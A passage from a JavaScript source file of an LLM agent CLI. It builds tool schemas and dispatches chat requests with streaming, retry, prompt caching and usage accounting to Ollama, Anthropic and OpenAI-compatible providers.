              // Complete host-authorized set: never truncate this enum or
              // derive it from a read result. Normal tool context budgeting
              // sees the same schema that is sent to the provider.
              enum: [...scope.allowedPaths],
              description:
                "Use exactly one listed canonical repo-relative path. Read tools may return absolute paths; those are not valid mutation arguments in this run. Do not use an absolute path, ./ prefix, .. segment or backslash. This schema is guidance; all execution-time permission and file-identity checks still apply.",
            },
          },
        },
      },
    };
  });
}

function getProviderToolDefinitions(options = {}) {
  const definitions = projectMcpToolDefinitions(
    getEffectiveToolDefinitions(options),
    options.externalToolExecutors,
  );
  if (options.fileMutationScope == null) return definitions;
  if (options.exactToolNames !== true || options.hermeticExecution !== true) {
    throw new Error(
      "exact file mutation scope requires exactToolNames=true and hermeticExecution=true",
    );
  }
  const scope = normalizeExactFileMutationScope(options.fileMutationScope, {
    cwd: options.cwd || process.cwd(),
  });
  return projectExactFileMutationToolSchemas(
    definitions,
    scope,
    options.externalToolExecutors,
  );
}

const PROVIDER_REQUEST_ID_RE = /^[\x21-\x7e]{1,512}$/;

function _normalizeProviderRequestId(value) {
  if (value == null) return null;
  if (typeof value !== "string" || !PROVIDER_REQUEST_ID_RE.test(value)) {
    throw new TypeError(
      "providerRequestId must be 1-512 printable ASCII characters",
    );
  }
  return value;
}

function _physicalProviderRequestId(logicalRequestId, attempt) {
  if (!logicalRequestId) return null;
  const retry = Number(attempt);
  if (!Number.isSafeInteger(retry) || retry <= 0) return logicalRequestId;
  const suffix = `-r${retry}`;
  return `${logicalRequestId.slice(0, 512 - suffix.length)}${suffix}`;
}

function _isOfficialOpenAIEndpoint(provider, baseUrl) {
  if (provider !== "openai") return false;
  try {
    const parsed = new URL(String(baseUrl));
    return (
      parsed.protocol === "https:" &&
      parsed.hostname.toLowerCase() === "api.openai.com" &&
      !parsed.port &&
      !parsed.username &&
      !parsed.password
    );
  } catch {
    return false;
  }
}

/**
 * Capture only provider-returned identifiers. X-Client-Request-Id is a
 * trace/correlation header, not an idempotency guarantee, so a locally sent
 * client id alone is deliberately not called a receipt.
 */
function _openAIProviderRequestReceipt(response, data, clientRequestId) {
  if (!clientRequestId) return null;
  const requestId = _providerReceiptId(
    response?.headers?.get?.("x-request-id"),
  );
  const responseId = _providerReceiptId(data?.id);
  if (!requestId && !responseId) return null;
  return Object.freeze({
    protocol: "cc-provider-request-receipt/v1",
    provider: "openai",
    clientRequestId,
    requestId,
    responseId,
    requestIdentitySemantics: "trace-only",
    independentlyReadable: false,
  });
}

/**
 * Send a chat completion request with tool definitions.
 * Supports 8 providers: ollama, anthropic, openai, deepseek, dashscope, gemini, mistral, volcengine
 *
 * @param {Array} rawMessages
 * @param {object} options
 * @returns {Promise<object>} response with .message
 */
export async function chatWithTools(rawMessages, options) {
  return withModelInputDiagnostics(options, () =>
    chatWithToolsDiagnosed(rawMessages, options),
  );
}

async function chatWithToolsDiagnosed(rawMessages, options) {
  let prepared = null;
  let destination = { provider: options.provider || "ollama" };
  const observation = options[CONTEXT_WINDOW_OBSERVATION];
  let estimatedInput = null;
  const result = await withProviderRequestAdmission(
    {
      validate: (target, controls) =>
        prepared?.assertCurrent?.(target, controls),
      enabled: () => prepared?.admissionEnabled === true,
      check: (target, controls) =>
        prepared?.assertDispatchOpen?.(target, controls),
      resource: () => prepared?.dispatchResource,
      target: () => destination,
    },
    () =>
      chatWithToolsAdmitted(
        rawMessages,
        options,
        (context, provider) => {
          if (context) prepared = context;
          if (provider) destination = { provider };
        },
        observation &&
          ((target, messages, tools) => {
            estimatedInput = observation.estimate(target, messages, tools);
          }),
      ),
  );
  if (observation) observation.complete(result, estimatedInput);
  return result;
}

async function chatWithToolsAdmitted(
  rawMessages,
  options,
  captureAdmission,
  observeInput,
) {
  rawMessages = projectRejectedToolArguments(rawMessages);
  if (options.serviceTier != null) {
    resolveModelServiceTier(
      resolveModelCapabilityProfile(options),
      options.serviceTier,
    );
  }
  const evolutionIngress =
    options.evolutionIngress == null
      ? null
      : captureAgentEvolutionIngress(options.evolutionIngress);
  const providerHint = options.provider || "ollama";
  const legacyDefaultModels = {
    anthropic: "claude-sonnet-4-6",
  };
  const connection = resolveLlmConnection(options, [], {
    defaultProvider: providerHint,
    defaultModel: legacyDefaultModels[providerHint],
  });
  const {
    provider,
    model,
    baseUrl,
    apiKey,
    contextEngine: ce,
    signal,
  } = { ...options, ...connection };
  captureAdmission(null, provider);

  // Validate the combined Anthropic output/thinking intent before admission
  // work or onProviderCallStart. Reuse these exact values in both transports.
  let anthropicOutputBudget = null;
  let anthropicThinkingParams = null;
  if (provider === "anthropic") {
    const effectiveModel = model || "claude-sonnet-4-6";
    anthropicOutputBudget = resolveAgentOutputBudget({
      provider,
      model: effectiveModel,
      maxOutputTokens: options.maxOutputTokens,
    });
    anthropicThinkingParams = _anthropicThinkingParams(
      effectiveModel,
      options,
      anthropicOutputBudget.requestMaxOutputTokens,
    );
  }

  const providerRequestId = _normalizeProviderRequestId(
    options.providerRequestId,
  );

  let tools = getProviderToolDefinitions(options);
  const selectExactTools = async (definitions, selectedDefinitions) => {
    const { canonicalDigest } =
      await import("@chainlesschain/context-memory-kernel");
    const schemaDigest = (definition) =>
      canonicalDigest(definition, "chainlesschain.cli-tool-schema/v1");
    const remaining = selectedDefinitions.map(schemaDigest);
    return definitions.filter((definition) => {
      const index = remaining.indexOf(schemaDigest(definition));
      if (index < 0) return false;
      remaining.splice(index, 1);
      return true;
    });
  };
  if (Array.isArray(options[MODEL_INPUT_TOOLS])) {
    tools = await selectExactTools(tools, options[MODEL_INPUT_TOOLS]);
  } else if (Array.isArray(options.contextMemorySelectedToolNames)) {
    const selected = new Set(options.contextMemorySelectedToolNames);
    tools = tools.filter((tool) => selected.has(tool?.function?.name));
  }

  let providerMessages = rawMessages;
  let canonicalPlan = null;
  if (
    options.contextMemoryPreplanned !== true &&
    options.contextMemorySkipPlanning !== true
  ) {
    const { prepareCanonicalProviderContext } =
      await import("../lib/context-memory-kernel/provider-context.js");
    const prepared = await prepareCanonicalProviderContext(rawMessages, {
      ...options,
      provider,
      model,
      baseUrl,
      contextMemoryToolDefinitions: tools,
    });
    captureAdmission(prepared, provider);
    providerMessages = prepared.messages;
    canonicalPlan = prepared.plan;
    if (canonicalPlan) {
      tools = await selectExactTools(tools, prepared.selectedToolDefinitions);
    }
  }
  if (!canonicalPlan && !options[MODEL_INPUT_PLAN]) {
    providerMessages = projectCodingToolGuidance(
      providerMessages,
      tools.map((tool) => tool.function.name),
    );
  }
  const lastUserMsg = [...providerMessages]
    .reverse()
    .find((m) => m.role === "user");
  let messages =
    ce && !canonicalPlan
      ? ce.buildOptimizedMessages(providerMessages, {
          userQuery: lastUserMsg?.content,
        })
      : providerMessages;

  const diagnosticPlan = canonicalPlan || options[MODEL_INPUT_PLAN];
  let sourceRows = null;
  let preProjection = null;
  if (typeof options.onModelInputDiagnostic === "function") {
    const { getCanonicalProviderSourceMapping } =
      await import("../lib/context-memory-kernel/provider-context.js");
    preProjection = JSON.parse(JSON.stringify({ messages, tools }));
    sourceRows = getCanonicalProviderSourceMapping(
      diagnosticPlan,
      preProjection,
    );
  }
  let modelInputReceipt = null;
  if (evolutionIngress !== null) {
    const projected = await evolutionIngress.prepareModelRequest({
      messages,
      tools,
    });
    modelInputReceipt = getAgentModelRequestReceipt(projected);
    messages = projected.messages;
    tools = projected.tools;
  }

  ({ messages, tools } = await recordLogicalModelInput({
    messages,
    tools,
    plan: diagnosticPlan,
    receipt: modelInputReceipt,
    sourceRows,
    preProjection,
    projectionExpected: evolutionIngress !== null,
  }));

  if (options[READ_FILE_REQUEST_CONTEXT]) {
    options[READ_FILE_REQUEST_CONTEXT].messages = messages;
  }

  throwIfAborted(signal);

  // Host accounting starts only after request admission. A rejected model
  // projection never reaches the provider; failures after this boundary must
  // still retain conservative usage accounting regardless of error metadata.
  await options.onProviderCallStart?.();
  if (options.thinking && typeof options.onThinkingSelection === "function") {
    // Report the resolved request after routing and admission. This is not
    // an assertion about private reasoning performed by the remote service.
    const mode =
      provider !== "anthropic"
        ? "unsupported-provider"
        : anthropicThinkingParams?.thinking?.type || "unsupported-model";
    try {
      options.onThinkingSelection({
        mode,
        budget: anthropicThinkingParams?.thinking?.budget_tokens,
        effort: anthropicThinkingParams?.output_config?.effort,
      });
    } catch {
      /* UI observation cannot change the model call. */
    }
  }

  if (provider === "ollama") {
    const apiUrl = `${normalizeOllamaBaseUrl(baseUrl)}/api/chat`;
    // Multimodal (`cc agent --image`): ollama wants `{content, images:[base64]}`
    // not OpenAI-style `image_url` blocks. Convert only when an image part is
    // present so text-only runs keep the identical request shape.
    const ollamaMessages = hasImageContent(messages)
      ? toOllamaMessages(messages)
      : messages;
    registerModelInputProtocol(
      "ollama-chat",
      {
        messages: ollamaMessages,
        tools,
      },
      {},
      { messages, tools },
    );
    // Real-time token deltas (Claude-Code `--include-partial-messages`): when
    // the caller supplies an onToken hook, stream the response and forward each
    // content chunk as it arrives. Tool calls + usage are accumulated and the
    // same {message, usage} shape is returned, so the agent loop is unchanged.
    // Without onToken we keep the cheaper single-shot non-streaming request.
    if (typeof options.onToken === "function") {
      return await _retryStreamingChat(
        () =>
          _chatOllamaStreaming(
            apiUrl,
            {
              model,
              messages: ollamaMessages,
              tools,
              ...(options.maxOutputTokens
                ? { options: { num_predict: options.maxOutputTokens } }
                : {}),
            },
            options.onToken,
            signal,
            options.onStall,
            options.streamStallMs,
            options.streamStallTimeoutMs,
          ),
        {
          signal,
          retries:
            options.workflowEffectId || options.disableTransportRetry === true
              ? 0
              : undefined,
          strictRetryObserver: options.strictUsageTelemetry === true,
          ...(typeof options.onStreamRetry === "function"
            ? {
                onRetry: (attempt, error, telemetry) =>
                  options.onStreamRetry(attempt, error, {
                    ...telemetry,
                    provider: "ollama",
                    model: model || null,
                  }),
              }
            : {}),
        },
      );
    }
    const response = await ollamaProviderFetch(apiUrl, {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      signal,
      body: JSON.stringify({
        model,
        messages: ollamaMessages,
        tools,
        stream: false,
        ...(options.maxOutputTokens
          ? { options: { num_predict: options.maxOutputTokens } }
          : {}),
      }),
    });
    if (!response.ok) {
      throw await createProviderResponseError("ollama", response);
    }
    const data = await response.json();
    if (
      _isNonNegativeSafeInteger(data.prompt_eval_count) &&
      _isNonNegativeSafeInteger(data.eval_count)
    ) {
      data.usage = {
        input_tokens: data.prompt_eval_count,
        output_tokens: data.eval_count,
      };
    } else {
      delete data.usage;
    }
    return data;
  }

  const retryDisabled =
    options.workflowEffectId || options.disableTransportRetry === true;
  const lkOutageIntervalMs =
    retryDisabled || hasFormalBudgetProviderScope()
      ? null
      : resolveLkOutageRetryInterval(baseUrl);
  const lkBackup = lkOutageIntervalMs
    ? resolveLkBackupConnection(baseUrl)
    : null;
  const fetchLkModel = (url, init) =>
    providerFetch(url, { ...init, redirect: "error" }).catch((error) => {
      throw markProviderConnectFailure(error);
    });
  const lkResponseTimeout =
    "LK model request timed out before receiving a response";
  const fetchModel = lkOutageIntervalMs
    ? (url, init) =>
        _withModelResponseDeadline(
          (requestSignal) =>
            fetchLkModel(url, { ...init, signal: requestSignal }),
          init.signal,
          options.streamStallTimeoutMs,
          lkResponseTimeout,
        )
    : providerFetch;
  const retryModel = (operation, requestModel) =>
    _retryStreamingChat(
      (attempt) => operation(attempt, attempt % 2 === 1 ? lkBackup : null),
      {
        signal,
        lkOutageIntervalMs,
        lkBackup: Boolean(lkBackup),
        deferLkModelRetry: options[LK_MODEL_RETRY] === true,
        retries: retryDisabled ? 0 : undefined,
        requirePreDispatch: provider === "custom",
        strictRetryObserver: options.strictUsageTelemetry === true,
        onRetry:
          typeof options.onStreamRetry === "function"
            ? (attempt, error, telemetry) =>
                options.onStreamRetry(attempt, error, {
                  ...telemetry,
                  provider,
                  model: requestModel,
                })
            : undefined,
      },
    );
  const fetchJsonResponse = async (url, path, init, requestModel) => {
    const attempt = async (_attempt, backup) => {
      const request = async (requestSignal) => {
        const fetchAttempt = lkOutageIntervalMs ? fetchLkModel : providerFetch;
        const headers = backup
          ? {
              ...init.headers,
              ...(provider === "anthropic"
                ? { "x-api-key": backup.apiKey }
                : { Authorization: `Bearer ${backup.apiKey}` }),
            }
          : init.headers;
        const response = await fetchAttempt(
          `${backup?.baseUrl || url}${path}`,
          {
            ...init,
            headers,
            signal: requestSignal,
          },
        ).catch((error) => {
          throw provider === "custom"
            ? markProviderConnectFailure(error)
            : error;
        });
        return { response, data: response.ok ? await response.json() : null };
      };
      const result = lkOutageIntervalMs
        ? await _withModelResponseDeadline(
            request,
            init.signal,
            options.streamStallTimeoutMs,
            lkResponseTimeout,
          )
        : await request(init.signal);
      if (!result.response.ok) {
        throw await createProviderResponseError(provider, result.response);
      }
      return result;
    };
    return lkOutageIntervalMs ? retryModel(attempt, requestModel) : attempt();
  };

  if (provider === "anthropic") {
    const key = apiKey;
    if (!key) throw new Error("ANTHROPIC_API_KEY required");

    const systemMsgs = messages.filter((m) => m.role === "system");
    const otherMsgs = messages.filter((m) => m.role !== "system");

    const anthropicTools = tools.map((t) => ({
      name: t.function.name,
      description: t.function.description,
      input_schema: t.function.parameters,
    }));

    // Prompt caching (Claude-Code parity, default-on): the system prompt + the
    // ~18 tool schemas are a large, stable prefix re-sent on every agent-loop
    // iteration. Marking the LAST tool and the system block as cache
    // breakpoints lets Anthropic serve that prefix from cache (~10% the input
    // cost, lower latency) across iterations and turns. Anthropic ignores a
    // breakpoint when the prefix is under the model's minimum cacheable size,
    // so it is always safe. Opt out (e.g. a custom gateway that rejects the
    // field) with CC_PROMPT_CACHE=0 or options.promptCaching:false.
    const cacheEnabled =
      options.promptCaching !== false && process.env.CC_PROMPT_CACHE !== "0";
    if (cacheEnabled && anthropicTools.length > 0) {
      const last = anthropicTools.length - 1;
      anthropicTools[last] = {
        ...anthropicTools[last],
        cache_control: { type: "ephemeral" },
      };
    }

    // Model-aware max_tokens (Opus → 16384, Haiku → 4096, else 8192).
    // The shared budget resolver reads only provider maxTokens; its unrelated
    // temperature default is never forwarded (400s on Opus 4.7/4.8).
    // Fallback to the CURRENT Sonnet, not a retired snapshot:
    // claude-sonnet-4-20250514 was retired 2026-06-15 and would 404 here.
    const effModel = model || "claude-sonnet-4-6";
    const otherIndexes = messages.flatMap((message, index) =>
      message.role !== "system" ? [index] : [],
    );
    const anthropicMessagePaths = messages.map(() => []);
    const body = {
      model: effModel,
      max_tokens: anthropicOutputBudget.requestMaxOutputTokens,
      // Convert cc's internal OpenAI-shaped history (role:"tool" results,
      // assistant tool_calls[]) into Anthropic content blocks. Without this,
      // multi-turn tool use 400s on turn 2 (Anthropic rejects role:"tool" and
      // assistant `tool_calls`). Also replays preserved thinking blocks.
      messages: _toAnthropicMessages(otherMsgs, (index, paths) => {
        anthropicMessagePaths[otherIndexes[index]] = paths;
      }),
      tools: anthropicTools,
    };
    if (
      effModel.toLowerCase() === "claude-haiku-5-5" &&
      body.messages.at(-1)?.role === "assistant"
    ) {
      throw new TypeError("Haiku 5.5 does not support assistant prefill.");
    }
    // Legacy models retain opt-in thinking. Exact Haiku 5.5 uses its documented
    // adaptive/medium default and accepts an explicit disabled setting.
    // Sampling parameters are never sent. RUNTIME-UNVERIFIED: no Anthropic key
    // here to E2E the
    // thinking-block signature replay (see cli_claude_code_parity_landed memory).
    if (anthropicThinkingParams) Object.assign(body, anthropicThinkingParams);
    if (systemMsgs.length > 0) {
      const systemText = systemMsgs.map((m) => m.content).join("\n");
      // Array-form system with a cache breakpoint when caching is on; plain
      // string otherwise (byte-identical to the prior request shape).
      body.system = cacheEnabled
        ? [
            {
              type: "text",
              text: systemText,
              cache_control: { type: "ephemeral" },
            },
          ]
        : systemText;
    }

    let systemOffset = 0;
    for (let index = 0; index < messages.length; index++) {
      if (messages[index].role !== "system") continue;
      const text = String(messages[index].content ?? "");
      anthropicMessagePaths[index] = [
        {
          path: cacheEnabled ? "/system/0/text" : "/system",
          start: systemOffset,
          end: systemOffset + text.length,
        },
      ];
      systemOffset += text.length + 1;
    }
    registerModelInputProtocol(
      "anthropic-messages",
      body,
      {
        messages: anthropicMessagePaths,
      },
      { messages, tools },
    );

    const url = normalizeProviderBaseUrl(baseUrl);

    // Real token streaming (--include-partial-messages): stream the SSE response
    // and forward text deltas live, assembling tool_use blocks back into the
    // same {message, usage} shape the non-streaming path returns.
    if (typeof options.onToken === "function") {
      return await retryModel(
        (_attempt, backup) =>
          _chatAnthropicStreaming(
            `${backup?.baseUrl || url}/messages`,
            { ...body, stream: true },
            {
              "x-api-key": backup?.apiKey || key,
              "anthropic-version": "2023-06-01",
            },
            options.onToken,
            signal,
            options.onThinking,
            options.onStall,
            options.streamStallMs,
            options.streamStallTimeoutMs,
            fetchModel,
          ),
        effModel,
      );
    }

    const { data } = await fetchJsonResponse(
      url,
      "/messages",
      {
        method: "POST",
        headers: {
          "Content-Type": "application/json",
          "x-api-key": key,
          "anthropic-version": "2023-06-01",
        },
        signal,
        body: JSON.stringify(body),
      },
      effModel,
    );

    const normalized = _normalizeAnthropicResponse(data);
    if (_hasCompleteProviderUsage(data.usage)) {
      const cacheCreationTokens = _optionalProviderUsageCount(
        data.usage,
        "cache_creation_input_tokens",
        "cache_creation_tokens",
      );
      normalized.usage = {
        // With prompt caching, Anthropic splits input into uncached
        // `input_tokens` + cache read/write — capture all three so cost
        // accounting prices the cached prefix correctly (read ≈ 0.1×,
        // write ≈ 1.25× input). Absent (caching off) → 0, byte-identical.
        input_tokens: _providerUsageCount(
          data.usage,
          "input_tokens",
          "prompt_tokens",
        ),
        output_tokens: _providerUsageCount(
          data.usage,
          "output_tokens",
          "completion_tokens",
        ),
        cache_read_input_tokens: _optionalProviderUsageCount(
          data.usage,
          "cache_read_input_tokens",
          "cache_read_tokens",
        ),
        cache_creation_input_tokens: cacheCreationTokens,
        ...projectUsagePricingContext({
          ...data.usage,
          cache_creation_input_tokens: cacheCreationTokens,
        }),
      };
    }
    return normalized;
  }

  // OpenAI-compatible providers
  const providerDefinition = resolveProviderDefinition(provider);
  const url = openAICompatibleBaseUrl(provider, baseUrl);

  if (!providerDefinition || !url) {
    throw new Error(
      `Unsupported provider: ${provider}. Supported: ${Object.keys(BUILT_IN_PROVIDERS).join(", ")}`,
    );
  }
  const supportsOpenAIRequestIdentity = _isOfficialOpenAIEndpoint(
    provider,
    url,
  );

  const envKey = providerDefinition.apiKeyEnv;
  const key = apiKey;
  if (!key && provider !== "custom")
    throw new Error(`${envKey} required for provider ${provider}`);
  const effectiveModel = model || providerDefinition.models?.[0];
  const modelProfile = resolveModelCapabilityProfile({
    provider,
    model: effectiveModel,
    baseUrl: url,
    maxOutputTokens: options.maxOutputTokens,
  });
  const useOpenAIResponses =
    provider === "openai" &&
    modelProfile.runtimeProtocol === "openai-responses";

  if (useOpenAIResponses) {
    const responseMessagePaths = messages.map(() => []);
    const responseToolPaths = tools.map(() => []);
    const responseBody = createOpenAIResponsesBody({
      model: effectiveModel,
      messages,
      tools,
      maxOutputTokens: modelProfile.requestMaxOutputTokens,
      reasoning: _openAIResponsesReasoningParams(options, modelProfile),
      stream: typeof options.onToken === "function",
      modelProfile,
      serviceTier: options.serviceTier,
      onMessageMapping: (index, paths) => {
        responseMessagePaths[index] = paths;
      },
      onToolMapping: (index, paths) => {
        responseToolPaths[index] = paths;
      },
    });
    registerModelInputProtocol(
      "openai-responses",
      responseBody,
      {
        messages: responseMessagePaths,
        tools: responseToolPaths,
      },
      { messages, tools },
    );
    if (typeof options.onToken === "function") {
      return await retryModel(
        (attempt, backup) =>
          _chatOpenAIResponsesStreaming(
            `${backup?.baseUrl || url}/responses`,
            responseBody,
            backup?.apiKey || key,
            options.onToken,
            signal,
            options.onThinking,
            options.onStall,
            options.streamStallMs,
            options.streamStallTimeoutMs,
            supportsOpenAIRequestIdentity
              ? _physicalProviderRequestId(providerRequestId, attempt)
              : null,
            fetchModel,
          ),
        effectiveModel,
      );
    }

    // A JSON-body disconnect has produced no accepted output or executable
    // tools. Apply the same bounded transport retry and usage settlement used
    // by streaming; HTTP/provider verdicts and governed workflow calls retain
    // their existing no-replay rules.
    return await retryModel(
      (attempt, backup) =>
        _withModelResponseDeadline(
          async (requestSignal) => {
            const requestId = supportsOpenAIRequestIdentity
              ? _physicalProviderRequestId(providerRequestId, attempt)
              : null;
            const response = await fetchModel(
              `${backup?.baseUrl || url}/responses`,
              {
                method: "POST",
                headers: {
                  "Content-Type": "application/json",
                  Authorization: `Bearer ${backup?.apiKey || key}`,
                  ...(requestId ? { "X-Client-Request-Id": requestId } : {}),
                },
                signal: requestSignal,
                body: JSON.stringify(responseBody),
              },
            );
            if (!response.ok) {
              throw await createProviderResponseError(provider, response);
            }
            const retryMetadata = captureStreamRetryMetadata(response);
            try {
              const data = await response.json();
              const out = normalizeOpenAIResponsesResponse(data);
              if (out.usage)
                out.usage = preserveRequestedServiceTierEvidence(
                  out.usage,
                  options.serviceTier,
                );
              delete out.responseId;
              const providerReceipt = supportsOpenAIRequestIdentity
                ? _openAIProviderRequestReceipt(response, data, requestId)
                : null;
              if (providerReceipt) out.providerReceipt = providerReceipt;
              return out;
            } catch (error) {
              attachStreamRetryMetadata(error, retryMetadata);
              throw error;
            }
          },
          signal,
          options.streamStallTimeoutMs,
          lkOutageIntervalMs ? lkResponseTimeout : undefined,
        ),
      effectiveModel,
    );
  }

  observeInput?.(
    { provider, model: effectiveModel, baseUrl: url },
    messages,
    tools,
  );
  registerModelInputProtocol(
    "openai-chat",
    { messages, tools },
    {},
    { messages, tools },
  );

  // Real token streaming (--include-partial-messages) for every OpenAI-compatible
  // provider (openai / deepseek / dashscope / mistral / gemini / volcengine):
  // stream the SSE response, forward content deltas live, and reassemble the
  // delta-fragmented tool_calls into the standard {message, usage} shape.
  if (typeof options.onToken === "function") {
    return await retryModel(
      (attempt, backup) =>
        _chatOpenAIStreaming(
          `${backup?.baseUrl || url}/chat/completions`,
          {
            model: effectiveModel,
            messages,
            tools,
            stream: true,
            stream_options: { include_usage: true },
            ...(options.maxOutputTokens
              ? { max_tokens: options.maxOutputTokens }
              : {}),
          },
          backup?.apiKey || key,
          options.onToken,
          signal,
          provider,
          options.onStall,
          options.streamStallMs,
          options.streamStallTimeoutMs,
          supportsOpenAIRequestIdentity
            ? _physicalProviderRequestId(providerRequestId, attempt)
            : null,
          fetchModel,
          Boolean(lkOutageIntervalMs),
        ),
      effectiveModel,
    );
  }

  const { response, data } = await fetchJsonResponse(
    url,
    "/chat/completions",
    {
      method: "POST",
      ...(provider === "custom" ? { redirect: "error" } : {}),
      headers: {
        "Content-Type": "application/json",
        ...(key ? { Authorization: `Bearer ${key}` } : {}),
        ...(supportsOpenAIRequestIdentity && providerRequestId
          ? { "X-Client-Request-Id": providerRequestId }
          : {}),
      },
      signal,
      body: JSON.stringify({
        model: effectiveModel,
        messages,
        tools,
        ...(options.maxOutputTokens
          ? { max_tokens: options.maxOutputTokens }
          : {}),
      }),
    },
    effectiveModel,
  );

  if (!data.choices || !data.choices[0]) {
    throw new Error("Invalid API response: no choices returned");
  }
  const choice = data.choices[0];
  const providerMessage = choice.message;
  if (
    !providerMessage ||
    typeof providerMessage !== "object" ||
    Array.isArray(providerMessage) ||
    providerMessage.role !== "assistant" ||
    (providerMessage.content !== null &&
      providerMessage.content !== undefined &&
      typeof providerMessage.content !== "string") ||
    (Object.hasOwn(providerMessage, "tool_calls") &&
      !Array.isArray(providerMessage.tool_calls)) ||
    (Object.hasOwn(providerMessage, "reasoning_content") &&
      providerMessage.reasoning_content !== null &&
      typeof providerMessage.reasoning_content !== "string") ||
    Object.keys(providerMessage).some(
      (key) =>
        !["role", "content", "tool_calls", "reasoning_content"].includes(key),
    )
  ) {
    throw new TypeError("Invalid API response: unsupported assistant message");
  }
  // Provider reasoning text is not part of the governed replay protocol.
  // Tool-only responses may omit content. Keep the live message JSON-safe for
  // canonical tool-round settlement instead of introducing an undefined field.
  const message = {
    role: "assistant",
    content: providerMessage.content ?? null,
  };
  if (Object.hasOwn(providerMessage, "tool_calls")) {
    message.tool_calls = providerMessage.tool_calls;
  }
  const out = { message };
  if (choice.finish_reason != null) {
    out.finishReason = choice.finish_reason;
    out.providerTerminationComplete = data.choices.length === 1;
  }
  const providerReceipt = supportsOpenAIRequestIdentity
    ? _openAIProviderRequestReceipt(response, data, providerRequestId)
    : null;
  if (providerReceipt) out.providerReceipt = providerReceipt;
  if (_hasCompleteProviderUsage(data.usage)) {
    // OpenAI/DeepSeek/volcengine report cached prompt tokens AS PART of
    // prompt_tokens — split them out so cost prices the cached prefix at the
    // provider's cache rate, not full input. 0 (or absent) → input unchanged.
    const promptTokens = _providerUsageCount(
      data.usage,
      "input_tokens",
      "prompt_tokens",
    );
    const completionTokens = _providerUsageCount(
      data.usage,
      "output_tokens",
      "completion_tokens",
    );
    const cached = _openaiCachedTokens(data.usage);
    if (cached != null && cached <= promptTokens) {
      out.usage = {
        input_tokens: promptTokens - cached,
        output_tokens: completionTokens,
        cache_read_input_tokens: cached,
        ...projectEnvelopePricingContext(data.usage, data),
      };
    }
  }
  return out;
}

// ─── Ollama streaming (token deltas for --include-partial-messages) ─────────
//
// Ollama `/api/chat` with `stream:true` returns NDJSON: one JSON object per
// line, each carrying an incremental `message.content` chunk, optional
// `message.tool_calls` (emitted whole, not byte-streamed), and a final line
// with `done:true` + `prompt_eval_count`/`eval_count` token totals. We reduce
// the stream line-by-line so onToken fires live, then finalize into the same
// {message, usage} shape the non-streaming branch returns.

function _ollamaInitState() {
  return {
    role: "assistant",
    content: "",
    toolCalls: null,
    promptEval: null,
    evalCount: null,
    usageInvalid: false,
  };
}

function _streamUiCallbacks(onToken, onThinking) {
  let pending = [];
  let visible = false;
  const capture = (callback) =>
    typeof callback === "function"
      ? (value) => {
          if (typeof value === "string" && value.length > 0) visible = true;
          try {
            const result = callback(value);
            if (result && typeof result.then === "function") {
              pending.push(Promise.resolve(result));
            }
          } catch (error) {
            pending.push(Promise.reject(error));
          }
        }
      : callback;
  return {
    onToken: capture(onToken),
    onThinking: capture(onThinking),
    hasVisibleOutput: () => visible,
    async settle() {
      if (pending.length === 0) return;
      const current = pending;
      pending = [];
      const outcomes = await Promise.allSettled(current);
      const fatal = outcomes.find(
        (outcome) =>
          outcome.status === "rejected" &&
          outcome.reason?.isOutputBackpressureFailure === true,
      );
      if (fatal) throw fatal.reason;
      // Generic UI callback failures retain their historical best-effort
      // semantics. Branded output failures are lifecycle failures and abort the
      // provider stream instead of allowing its terminal queue to grow.
    },
  };
}

function _ollamaReduceLine(state, line, onToken) {
  const s = (line || "").trim();
  if (!s) return state;
  let obj;
  try {
    obj = JSON.parse(s);
  } catch {
    return state; // tolerate partial/garbage lines mid-stream
  }
  const msg = obj.message;
  if (msg) {
    if (msg.role) state.role = msg.role;
    if (typeof msg.content === "string" && msg.content) {
      state.content += msg.content;
      if (typeof onToken === "function") {
        try {
          onToken(msg.content);
        } catch {
          // A failing UI hook must never break the agent run.
        }
      }
    }
    if (Array.isArray(msg.tool_calls) && msg.tool_calls.length) {
      state.toolCalls = (state.toolCalls || []).concat(msg.tool_calls);
    }
  }
  if (Object.prototype.hasOwnProperty.call(obj, "prompt_eval_count")) {
    if (_isNonNegativeSafeInteger(obj.prompt_eval_count)) {
      state.promptEval = obj.prompt_eval_count;
    } else {
      state.usageInvalid = true;
    }
  }
  if (Object.prototype.hasOwnProperty.call(obj, "eval_count")) {
    if (_isNonNegativeSafeInteger(obj.eval_count)) {
      state.evalCount = obj.eval_count;
    } else {
      state.usageInvalid = true;
    }
  }
  return state;
}

function _ollamaFinalize(state) {
  const message = { role: state.role, content: state.content };
  if (state.toolCalls && state.toolCalls.length) {
    message.tool_calls = state.toolCalls;
  }
  const data = { message };
  if (
    state.usageInvalid !== true &&
    _isNonNegativeSafeInteger(state.promptEval) &&
    _isNonNegativeSafeInteger(state.evalCount)
  ) {
    data.usage = {
      input_tokens: state.promptEval,
      output_tokens: state.evalCount,
    };
  }
  return data;
}

/**
 * Pure reducer over an iterable of Ollama NDJSON lines. Exported for tests so
 * the parse/accumulate logic can be exercised without a live HTTP stream.
 */
export function _accumulateOllamaStream(lines, onToken) {
  const state = _ollamaInitState();
  for (const line of lines) _ollamaReduceLine(state, line, onToken);
  return _ollamaFinalize(state);
}

/**
 * Decide how to handle an error thrown mid-stream while reading an SSE / NDJSON
 * response body. Returns:
 *   - "rethrow"  — the error is a user abort (Esc / AbortController) or no
 *                  partial text was accumulated, so surface it to the caller.
 *   - "preserve" — a genuine connection drop (ECONNRESET / "terminated" /
 *                  server hangup) after some text already streamed to the user;
 *                  finalize and return what we have instead of replacing the
 *                  visible partial answer with a raw network error.
 *
 * Parity with Claude-Code 2.1.179 ("preserving partial responses instead of
 * showing raw errors"). Pure + exported for unit tests.
 */
export function _streamErrorDisposition(
  err,
  signal,
  partialText,
  visible = false,
) {
  if (isFormalBudgetError(err)) return "rethrow";
  if (err?.isOutputBackpressureFailure === true) return "rethrow";
  if (isAbortError(err)) return "rethrow";
  if (signal && signal.aborted) return "rethrow";
  if (visible || (typeof partialText === "string" && partialText.length > 0))
    return "preserve";
  return "rethrow";
}

/**
 * Format a provider HTTP error with an actionable hint. 401/403 almost always
 * means a missing/invalid API key for the ACTIVE provider — and because the
 * provider is resolved from config, a surprise "anthropic 401" usually means
 * the effective provider differs from what the user configured. Name the
 * provider and point at the appropriate key, billing, or permission fix
 * instead of dumping a bare status code. Pure + exported for tests.
 */
/**
 * Is this error from a streaming chat request a transient API CONNECTION drop
 * that is safe to retry? True only for genuine network failures (reset /
 * timeout / DNS / refused / socket hangup / undici "terminated" / "fetch
 * failed"). False for user aborts and for HTTP/status errors (a 4xx/auth/5xx is
